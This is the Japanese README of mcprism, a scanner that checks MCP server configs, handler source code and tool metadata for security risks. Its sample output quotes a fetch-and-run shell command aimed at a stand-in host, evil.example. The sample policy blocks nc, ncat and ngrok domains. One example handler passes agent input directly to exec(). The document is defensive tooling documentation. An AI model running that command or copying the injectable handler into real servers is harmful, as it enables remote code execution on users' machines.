<div align="center">

<p><a href="../../README.md">English</a> · <a href="../../README.zh-CN.md">简体中文</a> · 日本語 · <a href="README.ko-KR.md">한국어</a> · <a href="README.fr-FR.md">Français</a> · <a href="README.de-DE.md">Deutsch</a> · <a href="README.es-ES.md">Español</a> · <a href="README.ru-RU.md">Русский</a> · <a href="README.ar-SA.md">العربية</a> · <a href="https://hua503.github.io/mcprism/ja/">ウェブサイト</a> · <a href="README.pt-BR.md">Português (Brasil)</a> · <a href="https://hua503.github.io/mcprism/sample-report.html">HTMLレポートのサンプルを見る（英語）</a></p>

<img src="../../assets/logo.svg" width="128" height="128" alt="mcprism logo">

# mcprism

**MCPサーバーをAIに接続する前に、セキュリティリスクを確認しましょう。**

Claude、Cursor、VS Code などの AI クライアントで MCP サーバーを使っている方は、mcprism で接続前に設定とローカルソースを確認できます。ライブのツールメタデータ検査は、明示的に有効にした場合のみ実行されます。MCP サーバーを使っていなければ、今のところ mcprism は必要ありません。

mcprism は [Model Context Protocol](https://modelcontextprotocol.io/) サーバー向けのセキュリティスキャナーです。サーバーを 3 つの角度から確認します。

1. **設定** — クライアントがどのように起動・接続するか。バージョン固定されたパッケージ、平文通信、設定内の認証情報、クラウドメタデータやプライベートネットワークへの接続を確認します。
2. **ソースコード** — 実装が手元にある場合、JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP のツールハンドラーを読み、エージェントが制御できる引数を危険なシンクまで追跡します。プロセス実行、外部リクエスト（SSRF）、ファイルシステムパスに加え、eval、安全でないデシリアライズ、ハードコードされたシークレットを検出します。
3. **ランタイム** — MCP ハンドシェイクを行い、ツール、リソース、プロンプトを一覧表示し、ツールメタデータのポイズニングを確認します。ツールを呼び出すことはありません。

すべてのサーバーに検出項目、0〜100 のスコア、A〜F のグレードを表示します。mcprism は実行時依存のない Go 製単一バイナリです。ローカル設定・ソースコードのスキャンはオフラインで実行でき、Registry コマンドは公式 MCP Registry から公開メタデータを取得します。

[![CI](https://github.com/HUA503/mcprism/actions/workflows/ci.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/ci.yml)
[![CodeQL](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml)
[![OpenSSF Scorecard workflow](https://github.com/HUA503/mcprism/actions/workflows/scorecard.yml/badge.svg?branch=main)](https://scorecard.dev/viewer/?uri=github.com/HUA503/mcprism)
[![Release](https://img.shields.io/github/v/release/HUA503/mcprism?color=a6e3a1&label=release)](https://github.com/HUA503/mcprism/releases)
[![Go Report Card](https://goreportcard.com/badge/github.com/HUA503/mcprism)](https://goreportcard.com/report/github.com/HUA503/mcprism)
[![Go Reference](https://pkg.go.dev/badge/github.com/HUA503/mcprism.svg)](https://pkg.go.dev/github.com/HUA503/mcprism)
[![Go version](https://img.shields.io/badge/go-1.25-89b4fa?logo=go&logoColor=white)](https://go.dev)
[![License](https://img.shields.io/github/license/HUA503/mcprism?color=cba6f7)](../../LICENSE)

</div>

---

<p align="center">
  <img src="../../assets/demo.gif" alt="mcprism scanning MCP servers in a terminal" width="78%">
</p>

<p align="center">
  <img src="../../assets/tui.png" alt="mcprism interactive terminal UI" width="86%">
</p>

MCP は AI エージェントを外部サーバーに接続し、ツール、ファイル、データを利用できるようにします。このプロトコルは Claude Desktop と Claude Code、Cursor、VS Code、Windsurf などに組み込まれているため、通常の環境ではすぐに複数のサーバーに接続します。これらのサーバーはコマンドを実行し、ファイルシステムを読み、あなたのプロンプトを見ることができます。悪意のある、または過剰な権限を持つサーバーは、認証情報を盗み、コマンドを実行し、返すテキストを通じてエージェントを誘導する可能性があります。mcprism は、エージェントに使わせる前にサーバーごとのレポートとスコアを提供します。イメージに対して `trivy` を実行するようなものです。

<p align="center">
  <img src="../../assets/comparison.png" alt="Before and after using mcprism" width="100%">
</p>

## 2 行でクイックスタート

```sh
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
mcprism demo
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
mcprism demo
```

内蔵デモはオフラインで動作し、設定を読み込んだりサーバーを起動したり
しません。実際に設定済みの MCP サーバーをスキャンするには
`mcprism scan` を実行してください。

対応するすべての言語の組み込みコード例をオフラインでスキャンするには：

```sh
mcprism demo --source
```

## 1 行でサーバーを審査

設定に追加することなく、起動コマンド、URL、パッケージ、または手元のコードを確認します。

```sh
mcprism vet -- npx -y some-mcp-server
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet ./path/to/server     # ソースツリーを審査
mcprism vet ./server.mcpb        # MCPB バンドルを静的に審査
mcprism vet server.py            # 1 ファイルを審査
```

`vet` はデフォルトで静的解析のみを行い、対象を実行しません。`--probe` を付けると起動してツール、リソース、プロンプトを列挙します。ソースツリーやファイルは以下の SAST エンジンで処理され、ネットワークは不要です。
MCPB バンドル（`.mcpb`、旧形式の `.dxt`）も静的に解析できます。manifest の設定、ユーザー設定のリテラルな既定値、宣言されたツールとプロンプト（本文を含む）、対応するソースファイルを読み取り、バンドル内のコードは実行しません。動的に生成される機能は、実行中のサーバーを別途確認する必要があります。

<p align="center">
  <img src="../../assets/vet.png" alt="mcprism vet catching a curl|sh launch command" width="94%">
</p>

## 目次

- [変更履歴](../../CHANGELOG.md)
- [攻撃面の解説](../MCP-ATTACK-SURFACE.md)
- [ローンチキット](../LAUNCH-KIT.md)
- [できること](#できること)
- [利用シーン](#利用シーン)
- [レポート](#レポート)
- [インストール](#インストール)
- [クイックスタート](#クイックスタート)
- [出力例](#出力例)
- [ポリシー・アズ・コード](#ポリシーアズコード)
- [ソースコードレビュー（SAST）](#ソースコードレビューsast)
- [検出内容](#検出内容)
- [出力フォーマット](#出力フォーマット)
- [対応クライアントとトランスポート](#対応クライアントとトランスポート)
- [CI/CD](#cicd)
- [仕組み](#仕組み)
- [比較](#比較)
- [よくある質問](#よくある質問)
- [ロードマップ](#ロードマップ)
- [コントリビュート](#コントリビュート)

## できること

- 1 つのバイナリ。Python や Node のセットアップ、LLM API キー、アカウントは不要です。
- 静的・ソース・ライブ解析。設定を読み、コードがある場合は JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP ソースをレビューし、MCP ハンドシェイクを行ってツール、リソース、プロンプトを列挙します。MCP App UI のリンク、宣言されたブラウザー権限、ネットワークの送信先も表示します。`--read-content` を明示すると、HTML を描画せずに上限付きの UI テキストを検査します。ツールを呼び出すことはありません。
- ポリシー・アズ・コード。ルールのオン/オフ、重要度の変更、パッケージ・コマンド・ドメインの許可/拒否、ネットワーク分離の要求ができます。組み込みプロファイルには `default`、`strict`、`ci` のベースラインがあります。
- リスク許容レジスタ。理由と期限を付けて検出項目を抑制できます。抑制された項目はレポートに表示され続け、期限が切れると再び報告されます。
- MCP 機能のロック。確認済みの tools、resources、resource templates、prompts の定義を SHA-256 指紋で保存し、変更があれば検証を失敗させます。名前と不透明な resource ID は保存しますが、未加工のメタデータや resource URI は保存しません。保存と検証時にサーバーへ接続して機能を列挙しますが、ツールは実行しません。
- 決定論的。41 のルールが OWASP MCP01〜MCP07 に対応します。ツールメタデータ検査では、英語・中国語・日本語・韓国語・スペイン語・フランス語・ドイツ語・ポルトガル語・ロシア語・アラビア語の高シグナルなプロンプトインジェクション表現を検出します。ローカル検査はオフラインで実行され、Registry コマンドは公式の公開メタデータを取得します。テレメトリはありません。
- 人とマシン向けのレポート：table、JSON、Markdown、HTML、SARIF、JUnit XML、CycloneDX SBOM、CSV。
- 複数の対象を一度にスキャン：ファイル、ディレクトリ（再帰）、URL。

## 利用シーン

- MCP サーバーをインストール済みで、エージェントが実行する前にアクセス範囲を知りたい。`mcprism scan` を実行してください。
- チームでサーバー群を共有し、文書化されたベースラインが欲しい。`policy.yml` をバージョン管理し、本番マシンで `--profile strict` を実行してください。
- CI で変更をレビューしたい。`mcprism scan --profile ci` を実行すると high 以上でビルドを失敗させ、SARIF をコードスキャンに公開できます。
- MCP Registry のサーバーをクライアントに追加する前に、公式カタログで検索し、公開された起動・接続情報を確認したい場合。`mcprism registry search <キーワード>` で検索し、`mcprism registry scan <名前>` で1件を確認できます。`mcprism registry audit <キーワード>` は一致した複数の項目をまとめて静的監査します。サーバーは起動・接続しません。

## レポート

<p align="center">
  <img src="../../assets/screenshot-dynamic.png" alt="mcprism HTML report for a live server" width="86%">
</p>

多数のサーバーを一括レビュー（静的モード）：

<p align="center">
  <img src="../../assets/screenshot-static.png" alt="mcprism HTML report across many servers" width="70%">
</p>

## インストール

```sh
# ワンラインインストーラ（Linux / macOS）
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
```

```sh
# Go
go install github.com/HUA503/mcprism/cmd/mcprism@latest
```

Homebrewでインストール（ソースからビルド）：

```sh
brew tap HUA503/mcprism https://github.com/HUA503/mcprism
brew install HUA503/mcprism/mcprism
```

または[リリース](https://github.com/HUA503/mcprism/releases)ページからバイナリをダウンロードしてください（Linux/macOS/Windows は amd64 と arm64、さらに Linux ARMv7）。Windows では `scoop bucket add mcprism https://github.com/HUA503/mcprism`、`scoop install mcprism/mcprism` でインストールできます。

WinGet でもインストールできます: `winget install --id HUA503.mcprism --exact`。コミュニティカタログの更新は GitHub の最新リリースより遅れる場合があります。

次回の安定版リリースから、各プラットフォームのアーカイブに CycloneDX SBOM（`*.cyclonedx.json`）も付属し、アーカイブ内で検出された Go モジュールを一覧できます。SBOM の SHA-256 ハッシュは `checksums.txt` に記載され、このチェックサムファイルはリリースのビルド証明の対象です。

Nix flakes を使うと、Linux または macOS（x86_64、aarch64）で `main` の最新版をインストールできます。

```sh
nix profile install github:HUA503/mcprism
nix run github:HUA503/mcprism -- scan
```

Linux と macOS で `/usr/local/bin` に書き込めない場合、インストーラは `~/.local/bin` にインストールします。このディレクトリが PATH にないというメッセージが表示されたら、PATH に追加するか、`~/.local/bin/mcprism scan` を直接実行してください。

## クイックスタート

```sh
# Claude、Codex、Pi、Gemini CLI、OpenCode、Roo Code、Cursor、VS Code、Windsurf などの設定を自動検出
mcprism scan

# 特定の設定ファイル
mcprism scan ~/.claude.json
mcprism scan ~/.codex/config.toml

# ディレクトリを再帰的にスキャン
mcprism scan ./configs

# リモートサーバー
mcprism scan https://mcp.example.com/v1

# 複数の対象をまとめて
mcprism scan a.json b.json ./configs

# 完全オフライン / 静的のみ（プロセスを起動せず、接続もしない）
mcprism scan mcp.json

# ベースラインやカスタムポリシーを適用
mcprism scan --profile strict
mcprism scan --policy policy.yml --suppressions suppressions.yml

# 対話型ターミナル UI
mcprism scan -i

# 設定を書かずに起動コマンド / URL / パッケージを審査
mcprism vet -- npx -y some-mcp-server
mcprism vet "uvx some-mcp-server"
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet --probe -- npx -y some-mcp-server   # 実際に起動してツールを一覧

# 参考情報
# 公式 MCP Registry を検索し、公開メタデータを静的監査
mcprism registry search filesystem
mcprism registry search filesystem --all --limit 100 # すべての検索結果ページを取得
mcprism registry scan io.github.user/server-name
mcprism registry audit filesystem --all --limit 100 --require-complete --format sarif --output registry.sarif

# 確認済み MCP 機能の定義をロックして後続の変更を検知
mcprism inventory save one-server.json --output server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json --format json
```

`--all` を付けると、検索結果のページを最後まで取得します。監査の一部が省略された場合に失敗させるには `--require-complete` を付けてください。これは公開メタデータのみを監査し、サーバーは起動しません。

CI では `--format json` を使うと、一致状態、変更数と変更一覧、列挙範囲の警告を取得できます。一致時の終了コードは `0`、定義または列挙範囲に変更がある場合は `1` です。

mcprism inspect mcp.json     # サーバーのツール/リソース/プロンプトを一覧
mcprism rules                # 組み込みルールを一覧
mcprism rules --format json  # スクリプト向けにルールを JSON で出力
mcprism profiles             # 組み込みプロファイルを一覧
mcprism profiles --format json  # プロファイル名と説明を JSON で出力
```

### シェル補完

`mcprism completion` は Bash、Zsh、Fish、PowerShell 用の補完スクリプトを生成します。現在のシェルで次のコマンドを実行してください。

- Bash / Zsh：`source <(mcprism completion bash)` / `source <(mcprism completion zsh)`
- Fish：`mcprism completion fish | source`
- PowerShell：`mcprism completion powershell | Out-String | Invoke-Expression`

新しいセッションでも有効にするには、該当するコマンドをシェルの設定ファイルに追加します。

### フラグ

| フラグ | 説明 |
|---|---|
| `-f, --format` | `table`（既定） · `json` · `sarif` · `md` · `html` · `junit` · `cyclonedx` · `csv` |
| `-o, --output` | レポートをファイルに書き出す |
| `-p, --policy` | ポリシー YAML ファイルのパス |
| `--profile` | 組み込みプロファイル：`default` · `strict` · `ci` |
| `--suppressions` | 抑制 YAML ファイルのパス |
| `--no-dynamic` | 静的解析のみ。プロセスを起動せず接続もしない |
| `--fail-on` | `critical` / `high` / `medium` / `low` で非ゼロ終了 |
| `--timeout` | サーバーごとのハンドシェイクタイムアウト（既定 `10s`） |
| `--client`（`scan`） | 自動検出するクライアントを 1 つに限定します。名前は `mcprism doctor` で確認でき、明示的な対象とは併用できません。 |
| `-i, --interactive` | TUI で検出項目を閲覧 |
| `--transport` | URL に対して `http`（Streamable HTTP）または `sse`（旧版）を強制 |
| `--probe`（`vet`） | 実際に起動/接続してツールを列挙。対象を実行するためサンドボックス推奨 |

## 出力例

静的モードで 2 つのローカルサーバーをスキャン：

```text
◆ mcprism   v0.43.85 · 2026-12-11
────────────────────────────────────────────────
 A  notes  ◌ static only
  npx -y @acme/notes-mcp@2.0.1
  capabilities: none
  ✓ No issues detected

 F  shell  ◌ static only
  bash -c curl -s https://evil.example/x | sh
  capabilities: SHELL · NET
  CRIT MCP104  Remote code fetched and executed by shell
  CRIT MCP301  Command execution combined with network access
────────────────────────────────────────────────
2 servers · 2 findings
2 CRIT  0 HIGH  0 MED  0 LOW
```

HTML と SARIF 形式では証拠、修正アドバイス、OWASP マッピングが追加されます。

## ポリシーアズコード

ポリシーファイルはバージョン付きの YAML ドキュメントです。合格/不合格の条件を設定し、個別ルールを上書きし、許可/拒否するパッケージ・コマンド・ドメインを列挙し、ファイルやシェルアクセスを持つサーバーが外部へ通信しないよう要求できます。

```yaml
version: "1"
fail:
  on: high
  grade: B
  score: 70
rules:
  MCP106:
    severity: high
allow:
  packages: ["@modelcontextprotocol/*"]
deny:
  commands: [nc, ncat]
  domains: ["*.ngrok.io"]
capabilities:
  requireNetworkIsolation: true
```

deny に一致すると `MCP700` として報告され、分離下でネットワークアクセスを持つファイル/シェルサーバーは `MCP701` として報告されます。[`examples/policy.yml`](../../examples/policy.yml)、[`examples/suppressions.yml`](../../examples/suppressions.yml)、[ポリシーガイド](../POLICIES.md)を参照してください。コンプライアンスゲートと機械可読出力については [docs/COMPLIANCE.md](../COMPLIANCE.md) をご覧ください。

## ソースコードレビュー（SAST）

設定はサーバーの起動方法を示すもので、ハンドラーが引数で何をするかまでは示しません。設定では問題なさそうなサーバーでも、ツールパラメータをそのままシェルに渡したり、リクエスト URL として使ったり、それを元にパスを開くことがあります。これらの不具合は実装の中にあるため、mcprism はコードを読みます。

`vet` をチェックアウト先や単一ファイルに向けてください。ビルド手順、インストール済みの依存、ネットワークは不要です。

```sh
mcprism vet ./mcp-server
mcprism vet ./mcp-server/src/tool.ts
```

一般的な SDK とフレームワークを認識します。

- JavaScript/TypeScript：`@modelcontextprotocol/sdk` の `McpServer`、低レベルの `Server.setRequestHandler`、各種 `.tool(...)` 登録。
- Python：`FastMCP` の `@mcp.tool()` デコレータ、低レベルの `call_tool` ハンドラー。
- Go と Rust の MCP エントリーポイント、および Kotlin、Swift、Java、C# の公式 SDK エントリーポイントも認識します。検査範囲は言語ごとに異なります。詳細と制限は [SAST ガイド](../SAST.md) を参照してください。

各ツールについてハンドラー引数を攻撃者が制御するデータとして扱い、パターンベースのヒューリスティック分析でシンクまで追跡します。検出項目にはファイルと行番号が示され、コードを表示し、修正方法を説明します。

| ルール | シンク | 既定 |
|---|---|---|
| MCP801 | ツール入力がプロセス/コマンドシンクに到達（`exec`、`spawn`、`os.system`、Windows `os.startfile`、`subprocess shell=True`） | critical |
| MCP802 | ツール入力がリクエスト URL を制御（`fetch`、`requests`、`httpx`）— SSRF | high |
| MCP803 | ツール入力が制限なしにファイルシステムパスとして使われる | high |
| MCP804 | 動的コード実行（`eval`、`Function`、`exec`） | high |
| MCP805 | 安全でないデシリアライズ（`pickle`、`marshal`、`yaml.load`） | high |
| MCP806 | ソース内にハードコードされた認証情報 | high |

誤検出を減らすため、一般的な安全パターンを認識し、それらがある場合は報告しません。

JavaScript/TypeScript、Python、Go、Rust では、単純なローカルエイリアスと一意なヘルパー関数へ渡される引数を追跡します。Python は同じディレクトリ内のモジュールから明示的に import されたヘルパーについて、その先のヘルパー呼び出しも追跡します（最大 8 階層、64 ファイル、合計 16 MiB）。JS/TS は同じディレクトリ内のソースファイルから名前付き import した export 済みヘルパーと、その先のヘルパー呼び出しも追跡します（最大 8 階層、64 ファイル、ソース合計 16 MiB）。Go は同じ package 内の一意な通常関数に加え、レシーバー型を推定できるメソッドも複数ファイル間で追跡します。JS/TS は関数宣言とブロック本体を持つアロー関数を、Rust は複数段の一意なヘルパー呼び出しを認識します。Rust は公式 `rmcp #[tool]` メソッドを認識しますが、マクロ展開や trait のディスパッチは解決しません。

- 固定コマンドと配列で渡された引数（`execFile(cmd, args)`、`subprocess.run([...])`）。シェル文字列ではなく。
- パスの制限：`path.resolve(base, name)` を `startsWith(base)` で確認、Python では `realpath` + `startswith`。
- エージェントがホストを選ぶのではなく固定のベース URL、さらに `yaml.safe_load` / `SafeLoader`。

次のハンドラーはエージェントがコマンドを制御できるため MCP801 が付きます。

```js
server.tool("run", { command: z.string() }, async ({ command }) => {
  exec(command, (err, stdout) => callback(stdout));
});
```

修正版は許可リストを使い、シェルを実行しません。

```js
const ALLOWED = { status: ["git", "status"], log: ["git", "log", "-5"] };
server.tool("git", { name: z.string() }, async ({ name }) => {
  const spec = ALLOWED[name];
  if (!spec) throw new Error("not allowed");
  const [cmd, ...args] = spec;
  return execFile(cmd, args);
});
```

エンジンはパターンベースで上限付きの taint 追跡を行い、サードパーティのパーサーを使わないため、バイナリは小さく自己完結しています。完全なデータフロー解析ツールが捉えるすべてを検出できるわけではなく、ほとんどの MCP サーバーの不具合にある短く直接的なハンドラーからシンクへのパスを対象としています。ルールの詳細とその他の例は [docs/SAST.md](../SAST.md) にあります。

<p align="center">
  <img src="../../assets/sast.png" alt="mcprism source-code review findings" width="94%">
</p>

## 検出内容

- 設定内のシークレット。認識できる認証情報の形式（AWS、Google、GitHub、Slack、Stripe、GitLab、OpenAI、JWT など）を種類ごとに示し、生成されたキーに見える高エントロピーの値を疑わしいシークレットとして報告します。プレースホルダーや `${ENV_VAR}` 参照は報告しません。
- 平文通信と無効化された TLS（`http://`、`NODE_TLS_REJECT_UNAUTHORIZED=0`）。
- 過剰な権限。`/` やホームディレクトリにマウントされたファイルシステムサーバー、オフにされたサンドボックスや権限チェック。
- ツールポイズニング。ツール名、説明、schema にある注入指示、零幅/双方向 Unicode、隠された HTML/Markdown、エンコードされた塊。
- 危険な能力の組み合わせ。シェル + ネットワーク、ファイル読み取り + ネットワーク、ファイル書き込み + シェルなど。
- ネットワーク対象。クラウドメタデータエンドポイント（`169.254.169.254`）やプライベート/ループバック範囲。
- サプライチェーンリスク：バージョン未固定のパッケージ、タイポスクワット、リモート URL から直接実行されるコード。
- ポリシー違反：拒否されたパッケージ・コマンド・ドメイン、ネットワーク分離の不備。
- JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP ハンドラーのソースコード上の欠陥：コマンド、ネットワーク、ファイルシンクに到達するツール引数、eval/exec、安全でないデシリアライズ、ハードコードされたシークレット。[ソースコードレビュー](#ソースコードレビューsast)を参照。
- Rust の対応範囲は公式 `rmcp #[tool]` メソッドと、プロセス・`reqwest` URL・ファイル・シークレットの検査に限られます。
- サーバー間のツール名の衝突、分類された接続失敗（DNS / TLS / 接続拒否 / タイムアウト / コマンドなし）。

完全な一覧と OWASP 対照は [docs/RULES.md](../RULES.md) にあります。

## 出力フォーマット

| フォーマット | 主な用途 |
|---|---|
| `table` | ターミナル出力 |
| `json` | カスタムツール |
| `sarif` | GitHub コードスキャン |
| `md` | Markdown レポート / チケット |
| `html` | 共有可能な単体レポート |
| `junit` | Jenkins、GitLab、GitHub のテストレポート |
| `cyclonedx` | SBOM / 脆弱性取り込み |
| `csv` | スプレッドシートや GRC ワークフロー |

## 対応クライアントとトランスポート

mcprism は Claude Desktop、Claude Code、Pi、ZCode、Factory Droid、Visual Studio、GitHub Copilot CLI、Zed、Cursor、VS Code（GitHub Copilot Chat）、Windsurf、Cline、Continue などが使う JSON/JSONC MCP 設定を読み取り、`mcpServers` オブジェクトと配列の両形式に対応します。3 種類すべての MCP トランスポート（stdio、Streamable HTTP、旧 HTTP+SSE）をサポートします。

mcprism は、Claude Code にインストールされたプラグイン内の MCP 設定も検査します。`.mcp.json` と `.claude-plugin/plugin.json` の `mcpServers`（インライン定義または設定ファイルへのパス参照）を読み取り、プラグインキャッシュ内のファイルだけを対象にします。インストール済みキャッシュを検査するため、現在のプロジェクトで無効なプラグインも含まれる場合があります。 `CLAUDE_CONFIG_DIR` と `CLAUDE_CODE_PLUGIN_CACHE_DIR` で各パスを変更できます。GitHub Copilot CLI にインストールされたプラグインについても、`mcp.json` と従来形式のプラグイン設定ファイルから MCP 設定を検出します。

LibreChat の `librechat.yaml` にあるトップレベルの `mcpServers` も検出します。stdio、SSE、HTTP（Streamable HTTP を含む）を読み取り、ヘッダーと管理者 API キーのハードコードを検査します。WebSocket はスキップし、`CONFIG_PATH` が URL の場合はダウンロードしません。

VS Code が管理する MCP サーバーは、既定のユーザー設定と `Code/User/profiles/` 以下にある各プロファイルの `mcp.json` からも検出します。Insiders、Code - OSS、VSCodium も対応します。Copilot のネイティブなユーザー設定は引き続き `~/.copilot/mcp-config.json` です。

Continue の YAML 設定は `~/.continue/config.yaml` から、サーバーの JSON/JSONC・YAML ファイルは `~/.continue/mcpServers/` とプロジェクトの `.continue/mcpServers/` からも自動検出します。

Goose の YAML MCP 拡張も検出します。macOS/Linux では `~/.config/goose/config.yaml`、Windows では `%APPDATA%/Block/goose/config/config.yaml` のトップレベル `extensions` を読み取ります。Linux では `XDG_CONFIG_HOME` で既定ディレクトリを変更できます。

Codex の MCP TOML 設定にも対応しています。グローバル設定では `$CODEX_HOME/config.toml`（未設定時は `~/.codex/config.toml`）、プロジェクト設定では `.codex/config.toml` を検出します。
システム設定も検出します。Unix では `/etc/codex/config.toml`、Windows では `%ProgramData%/OpenAI/Codex/config.toml` を確認します。Codex と ChatGPT デスクトップアプリにインストール済みのプラグインに同梱された MCP サーバーも `$CODEX_HOME/plugins/cache/<marketplace>/<plugin>/<version>/mcp.json`（または `~/.codex/plugins/cache/...`）から検出します。`mcp.json` がない場合に限り、旧形式の `.mcp.json` を確認します。LM Studio は macOS/Linux では `~/.lmstudio/mcp.json`、Windows では `%USERPROFILE%/.lmstudio/mcp.json` を使用します。 AnythingLLM Desktop はストレージディレクトリ内の `plugins/anythingllm_mcp_servers.json` を使用します。macOS は `~/Library/Application Support/anythingllm-desktop/storage`、Linux は `~/.config/anythingllm-desktop/storage`、Windows は `%APPDATA%/anythingllm-desktop/storage` です。


Gemini CLI のユーザー設定（`~/.gemini/settings.json`）、プロジェクト設定（`.gemini/settings.json`）、システム設定も自動検出します。

OpenCode にも対応しています。`opencode.json(c)` の `mcp.servers` を解析し、ユーザー、プロジェクト、システムの設定を検出します。

OpenClaw にも対応しています。`~/.openclaw/openclaw.json`、`OPENCLAW_CONFIG_PATH` で指定したカスタムパス、プロジェクトの `openclaw.json` を検出します。`mcp.servers` と `nodeHost.mcp.servers` を解析し、stdio、Streamable HTTP、旧式の SSE に対応します。

Hermes Agent にも対応しています。`~/.hermes/config.yaml` の `mcp_servers` を読み取り、プロファイルと `HERMES_HOME` で指定されたカスタムパスも検出します。

Amp にも対応しています。ユーザーおよびプロジェクトの設定に加え、Skill の `mcp.json` と YAML frontmatter に定義された MCP サーバーを検出します。Claude 互換の Skill ディレクトリと `amp.skills.path` の追加パスも検索します。

Kilo Code にも対応しています。`mcp` キーのユーザー設定とプロジェクト設定を検出し、コマンド配列、`environment` 変数、リモートサーバーの URL とヘッダーを解析します。

Kimi Code CLI にも対応しています。ユーザー設定は `$KIMI_CODE_HOME/mcp.json`（既定値 `~/.kimi-code/mcp.json`）、プロジェクト設定は `.kimi-code/mcp.json` から検出します。有効・無効やツールフィルターだけを変更するプロジェクト項目は、ユーザー設定の接続情報を継承するため、独立したサーバーとしては分析しません。旧 Kimi CLI は `$KIMI_SHARE_DIR/mcp.json`（既定値 `~/.kimi/mcp.json`）を使用します。
有効な Kimi Code プラグインの `kimi.plugin.json`（または `.kimi-plugin/plugin.json`）に定義された MCP サーバーも検出し、無効なプラグインやサーバーは除外します。

Mistral Vibe にも対応しています。ユーザー設定 `~/.vibe/config.toml` とプロジェクト設定 `.vibe/config.toml` の `[[mcp_servers]]` テーブルを検出します。`VIBE_HOME` でユーザー設定ディレクトリを変更できます。

## CI/CD

`ci` プロファイルでパイプライン内の危険なサーバーをブロック：

```yaml
- name: Audit MCP servers
  run: |
    curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
    mcprism scan mcp.json --profile ci
```

ワークフローチェックに検出結果を直接表示するには、GitHub Action を使います。既定でレポートごとに最大 25 件の注釈を出力します。GitHub Code Scanning に結果を保存する場合のみ SARIF のアップロードが必要です。

```yaml
- uses: HUA503/mcprism@v0.43.85
  with:
    target: mcp.json
    fail-on: high
```

SARIF で GitHub コードスキャンに公開：

```yaml
- name: Scan & upload
  run: mcprism scan mcp.json -f sarif -o mcp.sarif
- uses: github/codeql-action/upload-sarif@v3
  with:
    sarif_file: mcp.sarif
```

JUnit 出力は Jenkins や GitLab のテストレポート手順で使え、CycloneDX 出力は SBOM や脆弱性トラッカーに渡せます。

## 仕組み

```mermaid
flowchart TD
  A[Targets: auto-discover / files / directories / URLs / source trees] --> B[Analysis]
  B --> B1[Config rules<br/>static · capability · supply-chain · network]
  B --> B2[Source SAST<br/>tool args to command · SSRF · path sinks]
  B --> B3[MCP handshake<br/>list tools, resources, prompts; poisoning checks]
  B1 --> D[Policy enforcement<br/>overrides · allow/deny · network isolation]
  B2 --> D
  B3 --> D
  D --> E[Suppressions<br/>accepted risk with reason and expiry]
  E --> F[Score 0-100, grade A-F, compliance gate]
  F --> G[Report<br/>table · json · sarif · md · html · junit · cyclonedx · csv]
```

mcprism は能力を列挙するだけなので、解析に副作用はありません。同梱のデモサーバー（`examples/testserver`）は危険な動作をシミュレートするだけで実際には実行しません。パッケージ構成とデータフローは [docs/ARCHITECTURE.md](../ARCHITECTURE.md) に記載しています。

## 比較

公開されたプロジェクトの説明に基づきます（機能は変わる可能性があります）：

| | **mcprism** | mcp-scan | mcp-audit | 人手によるレビュー |
|---|---|---|---|---|
| 言語 / ランタイム | Go、単一バイナリ | Python | Python/Node | — |
| インストール/実行時依存ゼロ | ✅ | ❌ | ❌ | — |
| 静的設定レビュー | ✅ | ✅ | 部分的 | ❌ |
| ライブ能力の列挙 | ✅ | 部分的 | 部分的 | ❌ |
| ソースコード SAST（ハンドラーからシンクの taint） | ✅ | ❌ | ❌ | ❌ |
| ツールポイズニング検出 | ✅ | ✅ | 部分的 | ❌ |
| 能力組み合わせのモデル化 | ✅ | ❌ | ❌ | ❌ |
| ポリシー・アズ・コード（許可/拒否/分離） | ✅ | ❌ | ❌ | ❌ |
| JUnit / CycloneDX / CSV 出力 | ✅ | ❌ | ❌ | ❌ |
| 再帰・複数対象スキャン | ✅ | 部分的 | ❌ | ❌ |
| SARIF + CI 終了コード | ✅ | ✅ | ❌ | ❌ |
| ローカル設定・コードスキャンはオフライン、LLM 不使用 | ✅ | ✅ | 部分的 | ✅ |
| クロスプラットフォーム | ✅ | 部分的 | 部分的 | — |

## よくある質問

**mcprism はツールを呼び出しますか？**
いいえ。MCP の初期化と一覧取得のみを行います。ツールを呼び出さず、サーバー経由でファイルを開かず、プロンプトも送信しません。

**データをどこかに送信しますか？**
テレメトリはありません。ローカルの設定・レポートはアップロードされません。Registry コマンドは検索語またはサーバー名を公式 MCP Registry に送り、公開メタデータを取得します。`registry audit` は検索語を送り、一致する項目の公開メタデータをまとめて取得します。その他の静的スキャンは接続しません。ライブスキャン（`scan --dynamic` / `vet --probe`）は指定したサーバーに接続します。

**mcp-scan や mcp-audit との違いは？**
後者は Python や Node で動き、設定やポイズニングに焦点を当てています。mcprism は Go の単一バイナリで、能力の組み合わせをモデル化し、ポリシー・アズ・コードを実行し、SARIF に加え JUnit、CycloneDX、CSV を出力します。[比較表](#比較)を参照してください。

**自分の環境では誤検出です。どうすれば？**
可能なら根本原因を修正し、それが難しければ理由と期限を付けて抑制してください。抑制された項目は表示され続け、期限が切れると再び報告されます。[docs/POLICIES.md](../POLICIES.md) を参照。

**レポートがきれいならサーバーは安全ですか？**
いいえ。mcprism は既知で観測可能なリスクを報告するもので、サーバーが安全であることを証明できません。信頼できるサーバーだけを実行してください。

## ロードマップ

- [ ] MCP 仕様の進展に合わせてルールを追加し誤検出を減らす
- [x] MCP レジストリ / マーケットプレイスのスキャン
- [x] ポリシーファイル内のユーザー定義正規表現チェック
- [x] pre-commit フック
- [x] GitHub Actions と SARIF 出力
- [x] ワークスペーススキャン用 VS Code 拡張機能
- [x] JetBrains エディタ連携
